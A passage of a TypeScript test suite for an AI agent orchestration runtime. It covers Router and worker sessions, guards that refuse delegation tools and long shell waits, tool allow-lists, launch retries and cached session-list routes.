  for (const command of ['gh api repos/acme/widgets/pulls', 'echo "sleep"', 'grep sleep file', 'sleeper --help', 'command -v sleep'])
    expect(main(bash(command)) ?? '', command).not.toMatch(/^Reports, follow_up notices/)
  // A command that asks to hold the step longer than 30 seconds, however it waits, under any preset.
  const timed = (command: string, args: { timeoutMs?: number; run_in_background?: boolean } = {}) =>
    ({ name: 'bash', arguments: { command, description: 'x', ...args } })
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 120_000 }))).toMatch(/^Reports/)
  expect(main(timed("python3 -c 'import time;time.sleep(240)'", { timeoutMs: 600_000 }))).toMatch(/^Reports/)
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 20_000 }))).toBeUndefined()
  expect(main(timed('gh pr checks 7 --watch'))).toMatch(/^This shell waits up to 60 seconds by default: pass timeoutMs of at most 30000/)
  expect(main(timed('gh pr checks 7 --watch', { run_in_background: true }))).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true } })).toMatch(/^Reports/)
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 5_000 } })).toBeUndefined()
  // A worker waits for its own work as it needs.
  const { sessionId } = await acceptedTicket()
  expect(guards.get(sessionId)!(bash('sleep 60'))).toBeUndefined()
  // The main Session's role says so.
  expect(masterPrompt).toContain('Worker reports, follow_up notices, new candidates and a background job\'s end, with its output, arrive by themselves as messages')
})

it('renders only the current project knowledge in each project Router prompt', async () => {
  const create = controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>
  const ctx = (runtime as unknown as { ctx: Context }).ctx
  const render = (id: string) => sections.get(id)!.text({})
  const save = (router: string, summary: string) => runtime.knowledge!.checkpoint(runtime.knowledge!.read(router).receipt, [], summary)
  for (const [router, project, session, summary] of [
    ['r-isolation-a', 'project-isolation-a', 'session-isolation-a', 'A durable {{literal}}'],
    ['r-isolation-b', 'project-isolation-b', 'session-isolation-b', 'B durable state'],
  ] as const) {
    runtime.routers!.register(router, project, session)
    save(router, summary)
    await create({ sessionId: session, agentPreset: 'dsh-superagent-router' })
    await ctx.parallel('agent/created', { agent: agents.get(session) } as never)
  }
  const manual = 'session-isolation-manual'
  await create({ sessionId: manual, agentPreset: 'dsh-superagent-router' })
  await ctx.parallel('agent/created', { agent: agents.get(manual) } as never)
  expect(render('session-isolation-a')).toContain('[project project-isolation-a]')
  expect(render('session-isolation-a')).toContain('A durable {{literal}}')
  expect(sections.get('session-isolation-a')).toMatchObject({ interpolate: false })
  expect(render('session-isolation-a')).toContain('use its receipt')
  expect(render('session-isolation-a')).not.toContain('B durable state')
  expect(render('session-isolation-b')).toContain('B durable state')
  expect(render('session-isolation-b')).not.toContain('project-isolation-a')
  expect(render(manual)).not.toContain('[project ')
  save('r-isolation-a', 'A updated state')
  expect(render('session-isolation-a')).toContain('A updated state')
  expect(render('session-isolation-a')).not.toContain('A durable')
})

it.each(['ok', 'new-input', 'archive-refused'])('refreshes a staged Router, preserving knowledge and respecting idle admission: %s', async scenario => {
  const ctx = (runtime as unknown as { ctx: Context }).ctx
  const old = runtime.masterId, preset = 'dsh-superagent-router'
  const agent = agents.get(old)!
  const events = [{ type: 'user/message', seq: 0, time: 100, data: { content: [{ type: 'text', text: '决定使用本地存储' }] } }]
  agent.status = 'idle'; agent.inbox.nextTurn.length = 0
  Object.assign(agent, { runMaintenance: (job: (signal: AbortSignal) => Promise<void>) => job(new AbortController().signal) })
  Object.assign((agent as unknown as { session: object }).session, { snapshotEvents: () => events })
  controller.inspect.mockResolvedValue({ events })
  ctx.reflect.provide('sessions', { flush: async () => true })
  Object.assign(services.sessionPersistence!, { stat: async () => ({ header: { agentPreset: preset } }) })
  const archive = vi.fn(async () => {
    expect(runtime.masterId).not.toBe(old)
    expect(runtime.knowledge!.search('p', '存储', 1)).toHaveLength(1)
    if (scenario === 'archive-refused') throw new Error('background activity')
  })
  Object.assign(services.workspaceRegistry!, { archiveSession: archive, archivedSessionIds: ['manual-archive'] })
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  controller.create.mockImplementationOnce(async args => {
    await create(args)
    await ctx.parallel('agent/created', { agent: agents.get(args.sessionId) } as never)
    if (scenario === 'new-input') agent.inbox.nextTurn.push({} as UserMessage)
    return args
  })
  runtime.routers!.register('r', 'p', old)
  runtime.routerTasks!.create({ projectId: 'p', title: '待办：复核版本' })
  const iteration = await runTool(old, 'orchestrator_round', { op: 'open', params: JSON.stringify({ request_id: 'check', goal: '验证本地存储',
    rounds: [{ id: 'R1', title: '验证', acceptance: [{ id: 'proof', statement: '有证据' }] }] }) })
  const response = await api('POST', 'managed-routers/r/refresh', { sessionId: old, generation: 1 })
  expect(agent.cancel).not.toHaveBeenCalled()
  if (scenario === 'new-input') {
    expect(response.status).toBe(409)
    expect(runtime.masterId).toBe(old)
    expect(runtime.knowledge!.search('p', '存储', 1)).toEqual([])
    expect(archive).not.toHaveBeenCalled()
    return
  }
  expect(response).toMatchObject({ status: 200, body: { identity: { generation: 2 }, archived: { released: scenario === 'ok' } } })
  expect(archive).toHaveBeenCalledExactlyOnceWith(old)
  const next = runtime.masterId
  expect(sections.get(next)!.text({})).toContain('决定使用本地存储')
  expect(sections.get(next)!.text({})).toContain('待办：复核版本')
  expect(sections.get(next)!.text({})).toContain('验证本地存储')
  expect(await runTool(next, 'orchestrator_round', { op: 'status' })).toMatchObject({ runs: [{ run: iteration.run, round: 'R1' }] })
  expect(await runTool(next, 'orchestrator_knowledge_search', { query: '存储' })).toMatchObject({ items: [{ session_id: old, seq: 0 }] })
  controller.list.mockResolvedValue({ items: [old, next, 'manual-archive', 'visible'].map(sessionId => ({ sessionId, running: false, agentAvailable: true })) })
  expect(await runTool(next, 'orchestrator_worker_list', {})).toMatchObject({ total: 1, items: [{ session: 'visible' }] })
  expect(await runTool(next, 'orchestrator_worker_message', { session: old, text: 'test' })).toHaveProperty('refused')
  runtime.sessions.routerMessage('late-notice', 'late Router notice', old)
  const late = { routerId: old, workerId: 'worker', turn: 3, title: 'test', report: 'late worker answer' }
  expect(runtime.sessions.workerCompleted(late)).toBe('queued')
  await runtime.idle()
  expect(runtime.sessions.workerCompleted(late)).toBe('duplicate')
  const recipients = deliveries.mock.calls.map(([message]) => message).filter(message => /late Router notice|late worker answer/.test(message.text))
  expect(recipients.map(message => message.sessionId)).toEqual([next, next])
  if (scenario === 'ok') expect(tools.get(old)?.size).toBe(0)
  else expect(await runTool(old, 'orchestrator_knowledge_search', { query: '存储' })).toHaveProperty('refused')
})

it('creates and dispatches a direct ordinary worker once, using the native returned ID', async () => {
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  const actual = 'session-host-selected-worker'
  const nativeCreate = vi.spyOn(controller, 'create').mockImplementationOnce(async (args: { agentPreset: string }) => {
    await create({ ...args, sessionId: actual })
    return { sessionId: actual, agentPreset: args.agentPreset }
  })
  const input = { request_id: 'direct-test', directory, title: 'Direct task', text: 'Return a status note' }
  const tool = tools.get(runtime.masterId)!.get('orchestrator_worker_create')!
  const invoke = (args: typeof input) => tool.execute(args, { signal: new AbortController().signal })
  const [first, duplicate] = await Promise.all([invoke(input), invoke(input)])
  expect(first).toMatchObject({ session: actual, title: input.title, delivered: true, replayed: false })
  expect(duplicate).toMatchObject({ session: actual, delivered: true, replayed: true })
  expect(await invoke(input)).toMatchObject({ session: actual, replayed: true })
  expect(await invoke({ ...input, text: 'different' })).toMatchObject({ refused: expect.stringContaining('different task') })
  expect(nativeCreate.mock.calls.filter(([args]) => args.agentPreset === 'standard')).toHaveLength(1)
  expect(deliveries.mock.calls.filter(([message]) => message.sessionId === actual)).toHaveLength(1)
  expect(tools.get(actual)?.has('orchestrator_worker_create')).toBe(false)
})

it('retries a failed native worker creation with the same reserved ID and refuses invalid directories', async () => {
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  controller.create.mockImplementationOnce(async () => { throw new Error('temporary native creation failure') })
  const input = { request_id: 'retry-direct', directory, title: 'Retry task', text: 'Return status' }
  const invoke = (args: typeof input) => tools.get(runtime.masterId)!.get('orchestrator_worker_create')!
    .execute(args, { signal: new AbortController().signal })
  expect(await invoke(input)).toEqual({ refused: 'temporary native creation failure' })
  const reserved = controller.create.mock.calls.at(-1)![0].sessionId
  controller.create.mockImplementationOnce(async (args: { sessionId: string; agentPreset: string }) => {
    await create(args)
    return { sessionId: args.sessionId, agentPreset: args.agentPreset }
  })
  expect(await invoke(input)).toMatchObject({ session: reserved, delivered: true })
  expect(deliveries.mock.calls.filter(([message]) => message.sessionId === reserved)).toHaveLength(1)
  const count = controller.create.mock.calls.length
  expect(await invoke({ ...input, request_id: 'bad-path', directory: 'relative-path' })).toMatchObject({ refused: expect.stringContaining('absolute') })
  // A directory that does not exist is the person's to correct, and says so instead of leaking a native ENOENT.
  const missing = await invoke({ ...input, request_id: 'missing-dir', directory: join(directory, 'no-such-directory') })
  expect(missing).toMatchObject({ refused: expect.stringContaining('does not exist') })
  expect(JSON.stringify(missing)).not.toContain('ENOENT')
  // A file is not a working directory either.
  const filePath = join(directory, 'a-file.txt')
  writeFileSync(filePath, 'x')
  expect(await invoke({ ...input, request_id: 'not-a-dir', directory: filePath }))
    .toMatchObject({ refused: expect.stringContaining('not a directory') })
  expect(controller.create.mock.calls).toHaveLength(count)
})

it('returns a direct worker answer to the originating manual Router, never the master', async () => {
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  const routerId = 'session-origin-router', workerId = 'session-origin-worker'
  await create({ sessionId: routerId, agentPreset: 'dsh-superagent-router' })
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: agents.get(routerId) } as never)
  let finish!: () => void
  const idle = new Promise<void>(resolve => { finish = resolve })
  controller.create.mockImplementationOnce(async (args: { agentPreset: string }) => {
    await create({ ...args, sessionId: workerId })
    const worker = agents.get(workerId)! as unknown as { whenIdle: () => Promise<void> }
    worker.whenIdle = () => idle
    return { sessionId: workerId }
  })
  const tool = tools.get(routerId)!.get('orchestrator_worker_create')!
  await tool.execute({ request_id: 'answer-origin', directory, title: 'Origin test', text: 'Report status' },
    { signal: new AbortController().signal })
  const worker = agents.get(workerId)! as unknown as {
    status: string; inbox: { nextTurn: unknown[]; nextStep: unknown[] }
    session: { append: (type: string, data: unknown) => void; snapshotEvents: () => readonly unknown[] }
  }
  worker.inbox.nextTurn.length = 0; worker.inbox.nextStep.length = 0
  const at = Date.now(), turn = 3, from = 0
  Object.assign(worker.session, { snapshotEvents: () => [
    { type: 'turn/start', seq: from, time: at, data: { turn } },
    { type: 'assistant/message', seq: from + 1, time: at, data: { turn, message: { role: 'assistant', content: [{ type: 'text', text: 'Completed origin task' }] } } },
    { type: 'turn/end', seq: from + 2, time: at, data: { turn, reason: { kind: 'completed' } } },
  ] })
  worker.status = 'idle'
  finish()
  await Promise.resolve()
  await runtime.idle()
  const answers = deliveries.mock.calls.map(([message]) => message).filter(message => message.text.includes('Completed origin task'))
  expect(answers).toHaveLength(1)
  expect(answers[0]!.sessionId).toBe(routerId)
  expect(answers[0]!.sessionId).not.toBe(runtime.masterId)
})

it('keeps the created worker usable when the first delivery fails, and delivers it on retry', async () => {
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  const sessionId = 'session-delivery-retry'
  controller.create.mockImplementationOnce(async (args: { sessionId: string; agentPreset: string }) => {
    await create({ ...args, sessionId })
    return { sessionId }
  })
  const input = { request_id: 'delivery-retry', directory, title: 'Delivery retry', text: 'Do the work' }
  const invoke = (args: typeof input) => tools.get(runtime.masterId)!.get('orchestrator_worker_create')!
    .execute(args, { signal: new AbortController().signal })
  // The conversation exists after this failure; a retry must reuse it rather than create a second one.
  const failing = vi.spyOn(controller, 'resolveAgent').mockRejectedValueOnce(new Error('host was busy'))
  expect(await invoke(input)).toMatchObject({ refused: expect.stringContaining('host was busy') })
  failing.mockRestore()
  const created = controller.create.mock.calls.length
  expect(await invoke(input)).toMatchObject({ session: sessionId, delivered: true })
  expect(controller.create.mock.calls).toHaveLength(created)
  expect(deliveries.mock.calls.filter(([message]) => message.sessionId === sessionId)).toHaveLength(1)
})

it('sends two messages in the same millisecond as two deliveries, not one', async () => {
  const worker = 'session-two-in-a-row'
  const create = controller.create.getMockImplementation()! as (args: object) => Promise<void>
  await create({ sessionId: worker, agentPreset: 'standard' })
  const tool = tools.get(runtime.masterId)!.get('orchestrator_worker_message')!
  const signal = new AbortController().signal
  // `resolveWorker` reads the host's own conversation list; the double provides the one row being addressed.
  ;(controller as unknown as Record<string, unknown>).list = vi.fn(async () => ({ items: [{ sessionId: worker, running: false, agentAvailable: true, title: 'Two in a row' }] }))
  // Same millisecond on purpose: a time-based id would make the second look like a retry of the first.
  const now = vi.spyOn(Date, 'now').mockReturnValue(1_700_000_000_000)
  try {
    await tool.execute({ session: worker, text: 'first' }, { signal })
    await tool.execute({ session: worker, text: 'second' }, { signal })
  } finally { now.mockRestore() }
  const texts = deliveries.mock.calls.map(([message]) => message.text).filter(text => text === 'first' || text === 'second')
  expect(texts).toEqual(['first', 'second'])
  expect(new Set(deliveries.mock.calls.map(([message]) => message.id)).size).toBe(deliveries.mock.calls.length)
})

it('decorates a manually created Router with dispatch tools and delegation guards', async () => {
  const sessionId = 'session-manual-router'
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId, agentPreset: 'dsh-superagent-router' })
  const agent = agents.get(sessionId)!
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent } as never)
  expect(tools.get(sessionId)?.has('orchestrator_worker_message')).toBe(true)
  expect(tools.get(sessionId)?.has('orchestrator_route')).toBe(true)
  const guard = guards.get(sessionId)
  expect(guard).toBeTypeOf('function')
  for (const name of ['subagent', 'subagent_fork', 'workflow', 'delegate', 'spawn_teammate'])
    expect(guard!({ name, arguments: {} })).toMatch(/^This Router dispatches work instead of spawning it/)
  expect(guard!({ name: 'orchestrator_worker_message', arguments: {} })).toBeUndefined()
})

it('reads the Router role from the durable header when the preset registry cannot answer yet', async () => {
  // Reproduces the live failure: a person picked Router in the picker and sent a message at once, so decoration ran while
  // the registry/projection still answered nothing. The Session then kept only read/skill/read_image and could not
  // dispatch at all — a Router that could not route.
  const sessionId = 'session-header-router'
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId, agentPreset: 'dsh-superagent-router' })
  const agent = agents.get(sessionId)!
  const ctx = (runtime as unknown as { ctx: Context }).ctx as unknown as
    { get: (name: string) => unknown; parallel: Context['parallel'] }
  const realGet = ctx.get.bind(ctx)
  // Answer "no registry, no projection" for exactly the two lookups `routed()` makes, then restore.
  let silenced = 0
  ctx.get = ((name: string) => {
    if (name === 'agentPresets' || name === 'sessionProjections') { silenced++; return undefined }
    return realGet(name)
  }) as typeof ctx.get
  try {
    await ctx.parallel('agent/created', { agent } as never)
  } finally { ctx.get = realGet as typeof ctx.get }
  // The registry is asked and answers nothing — which is exactly the live condition — and the header decides.
  expect(silenced).toBeGreaterThan(0)
  expect(tools.get(sessionId)?.has('orchestrator_worker_create')).toBe(true)
  expect(tools.get(sessionId)?.has('orchestrator_worker_message')).toBe(true)
  expect(guards.get(sessionId)!({ name: 'subagent', arguments: {} }))
    .toMatch(/^This Router dispatches work instead of spawning it/)
  // And a standard Session still gets no dispatch tools, so this is the router preset rather than any Session.
  const plain = 'session-header-plain'
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId: plain, agentPreset: 'standard' })
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: agents.get(plain)! } as never)
  expect(tools.get(plain)?.has('orchestrator_worker_create') ?? false).toBe(false)
})

it('answers the routing question instead of throwing when a session has no durable header at all', async () => {
  // The live crash was `TypeError: Cannot read properties of undefined (reading 'agentPreset')`: a Session built without a
  // durable log has no `header`, and reading `.header.agentPreset` outside the guard took whole ticket runs down with it.
  // The header object itself is what has to go — deleting one field only ever yields `undefined` and would pass either way.
  const sessionId = 'session-no-header'
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId, agentPreset: 'standard' })
  const agent = agents.get(sessionId)!
  const session = (agent as unknown as { session: { header?: unknown; snapshotEvents?: unknown } }).session
  const realHeader = session.header
  session.header = undefined
  try {
    await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent } as never)
  } finally { session.header = realHeader }
  // A Session with no header cannot be shown to be a Router: no dispatch tools, no Router guard, and nothing threw.
  expect(tools.get(sessionId)?.has('orchestrator_worker_create') ?? false).toBe(false)
  expect(guards.get(sessionId) ?? undefined).toBeUndefined()
})

it('refuses the main Session delegation and tells it to route instead, while a worker keeps the tool', async () => {
  const main = guards.get(runtime.masterId)!
  // DSH mounts these profile-wide, so `restrict` cannot mask them; the guard is what refuses them per execution. Two
  // families reach `ctx.subagents`: DSH's own delegation tools, and AgentTeams, whose `spawn_teammate` starts a
  // continuable child per member — that one is live in this deployment's Router surface today.
  for (const name of ['subagent', 'subagent_fork', 'workflow', 'delegate', 'spawn_teammate']) {
    expect(main({ name, arguments: { prompt: 'do the thing' } }), name)
      .toMatch(/^This Router dispatches work instead of spawning it: call orchestrator_worker_create/)
  }
  // Routing itself is untouched: the guard must not become a wall in front of the one path the Router does use.
  expect(main({ name: 'orchestrator_route', arguments: { decisions: [] } })).toBeUndefined()
  // A worker dispatches through its own pipeline and keeps whatever the host composed for it.
  const { sessionId } = await acceptedTicket()
  const worker = guards.get(sessionId)!
  for (const name of ['subagent', 'subagent_fork', 'workflow', 'delegate', 'spawn_teammate'])
    expect(worker({ name, arguments: { prompt: 'do the thing' } }), name).toBeUndefined()
})

it('reads the main Session\'s preset from a registry with or without presetForSession, and takes standard\'s caps when it cannot', async () => {
  const watch = { name: 'bash', arguments: { command: 'gh pr checks 7 --watch', description: 'x' } }
  const route = { name: 'orchestrator_route', arguments: { decisions: [] } }
  const guard = async (registry: Record<string, unknown>, projections?: Record<string, unknown>) => {
    services.agentPresets = registry
    if (projections) services.sessionProjections = projections; else delete services.sessionProjections
    await (await restart()).ready
    return guards.get(runtime.masterId)!
  }
  // A released DSH's registry has no presetForSession: the projection says standard, so standard's caps apply, and the
  // other tools run.
  let main = await guard({ select: vi.fn() }, { stateOf: vi.fn((_session: unknown, key: string) => key === 'agentPreset' ? 'standard' : undefined) })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // Without the projection either, the preset it was created with counts: the router preset, whose surface has no shell —
  // so the command is refused as not the Router's own tool rather than advised about a wait.
  main = await guard({ select: vi.fn() })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This Router routes rather than works/)
  // The registry says standard though the Session was created with the router preset: standard's caps apply.
  main = await guard({ select: vi.fn(), presetForSession: () => 'standard' })
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // A registry that fails is read as standard, the safer caps, and the guard does not throw.
  main = await guard({ select: vi.fn(), presetForSession: () => { throw new Error('no projection') } })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
})

it('refuses an ended ticket\'s worker its tools, and restricts the main Session to the tools it may use', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  expect(guards.get(sessionId)!()).toBeUndefined()
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get(sessionId)!()).toBe('Ticket ended; new work needs a new authorized ticket')
  // The router keeps a closed ALLOW-list — its own `ROUTER_TOOLS` plus the tools it registers itself — so a profile tool or a
  // module mounted later can never join its surface. This double projects no schemas, so the retained names are the three
  // it always keeps and the mask admits nothing else.
  expect(restricts.get(runtime.masterId)).toEqual([{ allow: ['skill', 'read', 'read_image'] }])
  // A worker keeps only the profile's work tools: none that ask a person, change the profile, schedule or start work outside
  // the worker slots, reach other Sessions or edit documents, whenever they were registered.
  expect(restricts.get(sessionId)).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
})

it('gives an explicit ticket\'s worker a prompt without the limits of an inferred Mandate', async () => {
  const { sessionId } = await acceptedTicket()
  await runtime.idle()
  expect(sections.get(sessionId)!.text({})).not.toContain(mandateInstructions({ strength: 'inferred' }))
})

it('runs a launch that fails for a passing reason again on the launch backoff three times, then fails its ticket; a failed prepare fails at once', async () => {
  const original = controller.resolveAgent.getMockImplementation()! as (id: string) => Promise<unknown>
  const later = async (now: number) => {
    vi.useFakeTimers({ toFake: ['Date'], now })
    try { await runtime.pump(); await runtime.idle() } finally { vi.useRealTimers() }
  }
  for (const [index, error] of [Object.assign(new Error('Service Unavailable'), { status: 503 }), Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' })].entries()) {
    let tries = 0
    controller.resolveAgent.mockImplementation(async (id: string) => {
      if (String(id).startsWith('worker-')) { tries++; throw error }
      return original(id)
    })
    const { ticket } = await acceptedTicket(feishu(String(30 + index), `@bot 修 ${index}`, { root_id: undefined }))
    await runtime.idle()
    let now = Date.now()
    for (let attempt = 0; attempt < 3; attempt++) {
      expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toBeUndefined()
      now += 5000 * 2 ** attempt + 1000
      await later(now)
    }
    expect(tries).toBe(4)
    expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
    controller.resolveAgent.mockImplementation(original)
  }
  // A prepare command whose output names a passing failure is not run again on its own.
  const runs = () => subprocess.spawn.mock.calls.filter(([spec]) => (spec as { argv: string[] }).argv[0] === 'sh').length
  runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, prepare: 'exit 3' } })
  answers['sh -c exit 3'] = new Error('fatal: unable to access: The requested URL returned error: 503')
  const before = runs()
  const prepared = await acceptedTicket(feishu('40', '@bot 修 prepare', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed', summary: expect.stringContaining('503') })
  expect(runs()).toBe(before + 1)
  // A retry runs the prepare command again, for the directory it left empty was removed; resuming relaunches no failed launch.
  delete answers['sh -c exit 3']
  runtime.executor.resume()
  await runtime.idle()
  expect(runs()).toBe(before + 1)
  runtime.engine.retryTicket(prepared.ticket.id)
  await runtime.idle()
  expect(runs()).toBe(before + 2)
  expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
})

it('launches a queued Assignment once when the host resumes, and gives a failed launch\'s slot back', async () => {
  runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, maxWorkers: 1, prepare: 'exit 3' } })
  answers['sh -c exit 3'] = new Error('fatal: no such clone')
  const failed = await acceptedTicket(feishu('50', '@bot 修 一', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(failed.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
  // The failed launch holds no slot: the next ticket launches in the only one.
  delete answers['sh -c exit 3']
  const next = await acceptedTicket(feishu('51', '@bot 修 二', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(next.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
  // A third waits for the slot; resuming queues its launch again, which runs once the slot frees.
  const queued = await acceptedTicket(feishu('52', '@bot 修 三', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'pending' })
  runtime.executor.resume(); runtime.executor.resume()
  const launches = () => deliveries.mock.calls.filter(([call]) => call.sessionId === queued.sessionId).length
  ;(agents.get(next.sessionId)! as { status: string }).status = 'idle'
  await runtime.pump(); await runtime.idle()
  await vi.waitFor(() => expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' }))
  expect(launches()).toBe(1)
})

it('shows the settings history when one revision holds values its Source kind no longer accepts, without that revision\'s changes', async () => {
  const settings = runtime.store.settings()
  await runtime.settings.save('executor', { ...settings.executor, maxWorkers: 4 }, runtime.store.blockRevision('executor'), 'panel')
  await runtime.settings.save('executor', { ...runtime.store.settings().executor, maxWorkers: 5 }, runtime.store.blockRevision('executor'), 'panel')
  // A revision the migration left as an earlier version wrote it, which the Feishu kind's schema rejects.
  const revision = runtime.store.get(KV.settings.revision)!
  const stored = runtime.store.get(KV.settings.version(revision - 1))!
  runtime.store.set(KV.settings.version(revision - 1), { ...stored, settings: { ...stored.settings,
    sources: { ...stored.settings.sources, feishu: { enabled: true, config: { readPageSize: 'many' } } } } })
  const history = policyHistory(runtime.store, runtime.sources, policyVersion(runtime.store.settings()))
  expect(history.items.slice(0, 2)).toEqual([expect.objectContaining({ revision, changes: null }), expect.objectContaining({ revision: revision - 1, changes: null })])
  expect(history.items[2]).toMatchObject({ revision: revision - 2 })
})

it('restarts a worker whose shell job the host stop ended with the recovery note, as a worker mid-work', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'running the tests' })
  // Its turn ended with a test run in the background, so it is busy, not waiting.
  jobs.run(sessionId)
  const agent = agents.get(sessionId)! as { status: string }
  agent.status = 'idle'
  ;(runtime as unknown as { ctx: Context }).ctx.emit('agent/status', { agent, status: 'idle' } as never)
  await runtime.idle()
  expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'progress' })
  // The host stops, and its jobs end with it.
  jobs = jobRegistry(); services.jobs = jobs.service
  const next = await restart()
  await next.ready
  const recovered = next.store.tickets.get(ticket.id)!
  expect(recovered.assignments.map(item => item.state)).toEqual(['ended', expect.stringMatching(/^(pending|running)$/)])
  expect(recovered.inputs).toEqual([expect.objectContaining({ kind: 'text', text: expect.stringContaining('host restarted') })])
})

it('creates an Executor Session under the bundle\'s worker preset, and the main Session under its router preset', async () => {
  const { sessionId } = await acceptedTicket()
  const created = controller.create.mock.calls.map(([options]) => options as { sessionId: string; agentPreset: string })
  expect(created.find(options => options.sessionId === sessionId)).toMatchObject({ agentPreset: 'dsh-superagent-worker' })
  expect(created.find(options => options.sessionId === runtime.masterId)).toMatchObject({ agentPreset: 'dsh-superagent-router' })
})

/**
 * `GET router-sessions` scans the whole stored-Session corpus to read the durable headers, so it must not do that per
 * poll, and a scan that misses its deadline must not answer 500 — the client reads any failure as "the Router has no
 * conversations" and stops hiding the duplicate row, which is the reported "the Router row is back under its Workspace".
 */
describe('the Router rows survive a slow or failing header scan', () => {
  /** Swap in a persistence service whose `list` the case drives, then start a Runtime over it. */
  const host = async (list: ReturnType<typeof vi.fn>): Promise<Runtime> => {
    services.sessionPersistence = { list, flush: vi.fn(async () => {}),
      open: vi.fn(async () => ({ read: async () => ({ events: [] }), [Symbol.asyncDispose]: async () => {} })) }
    return restart()
  }
  const header = (id: string, agentPreset: string) => ({ id, agentPreset, createdAt: 1, cwd: directory })
  const routerHeader = () => [{ header: header('session-router-1', 'dsh-superagent-router') }]

  it('reuses one scan across polls instead of reading the corpus every 4 s', async () => {
    const list = vi.fn(async () => routerHeader())
    await host(list)
    const first = await api('GET', 'router-sessions')
    const second = await api('GET', 'router-sessions')
    expect(first).toMatchObject({ status: 200, body: { items: [expect.objectContaining({ sessionId: 'session-router-1' })] } })
    expect(second.status).toBe(200)
    expect((second.body as { items: { sessionId: string }[] }).items.map(row => row.sessionId)).toEqual(['session-router-1'])
    // One scan for two polls: the panel polls this route, and every poll used to cost a whole-corpus read.
    expect(list).toHaveBeenCalledTimes(1)
  })

  it('answers the last good rows when a later scan fails, instead of failing the route', async () => {
    let healthy = true
    const list = vi.fn(async () => {
      if (!healthy) throw new Error('the stored Session headers did not answer in time')
      return routerHeader()
    })
    await host(list)
    expect((await api('GET', 'router-sessions')).status).toBe(200)
    // Past the snapshot's reuse window, so this read really scans again — and this scan fails.
    healthy = false
    vi.useFakeTimers({ toFake: ['Date'] })
    try {
      vi.setSystemTime(Date.now() + 2500)
      const stale = await api('GET', 'router-sessions')
      expect(stale.status).toBe(200)
      expect((stale.body as { items: { sessionId: string }[] }).items.map(row => row.sessionId)).toEqual(['session-router-1'])
    } finally { vi.useRealTimers() }
  })

  /**
   * Three routes need the DSH session list in one poll: the group's rows, the panel's own list, and the Router chat's
   * dispatch titles. Each used to call `sessionController.list` separately, so a busy host queued them one after another
   * and `GET dsh-sessions` could answer 500 on its own. One shared read serves all three, and a failure answers the
   * previous list instead of a 500.
   */
  it('shares one DSH session list across the routes that all need it', async () => {
    // Self-contained: the header scan is healthy here, so `router-sessions` cannot fail for an unrelated reason.
    await host(vi.fn(async () => routerHeader()))
    controller.list.mockClear()
    expect((await api('GET', 'dsh-sessions')).status).toBe(200)
    const afterFirst = controller.list.mock.calls.length
    expect((await api('GET', 'router-sessions')).status).toBe(200)
    expect((await api('GET', 'router-chat?limit=5')).status).toBe(200)
    // At most one extra read (the snapshot may have aged past its 2 s reuse window between the three calls, and this
    // case runs on real time): what must not happen is one read per route.
    expect(controller.list.mock.calls.length).toBeLessThanOrEqual(afterFirst + 1)
    expect(controller.list.mock.calls.length).toBeLessThan(3)
  })

  it('answers the previous DSH session list when a later read fails, instead of answering 500', async () => {
    controller.list.mockResolvedValue({ items: [{ sessionId: 'session-listed', updatedAt: 5, agentAvailable: true, running: false, blank: false }] })
    expect((await api('GET', 'dsh-sessions')).status).toBe(200)
    controller.list.mockRejectedValue(new Error('the DSH session list did not answer in time; retry once the running turn ends'))
    vi.useFakeTimers({ toFake: ['Date'] })
    try {
      // Past the reuse window, so this route really reads again — and that read fails.
      vi.setSystemTime(Date.now() + 2500)
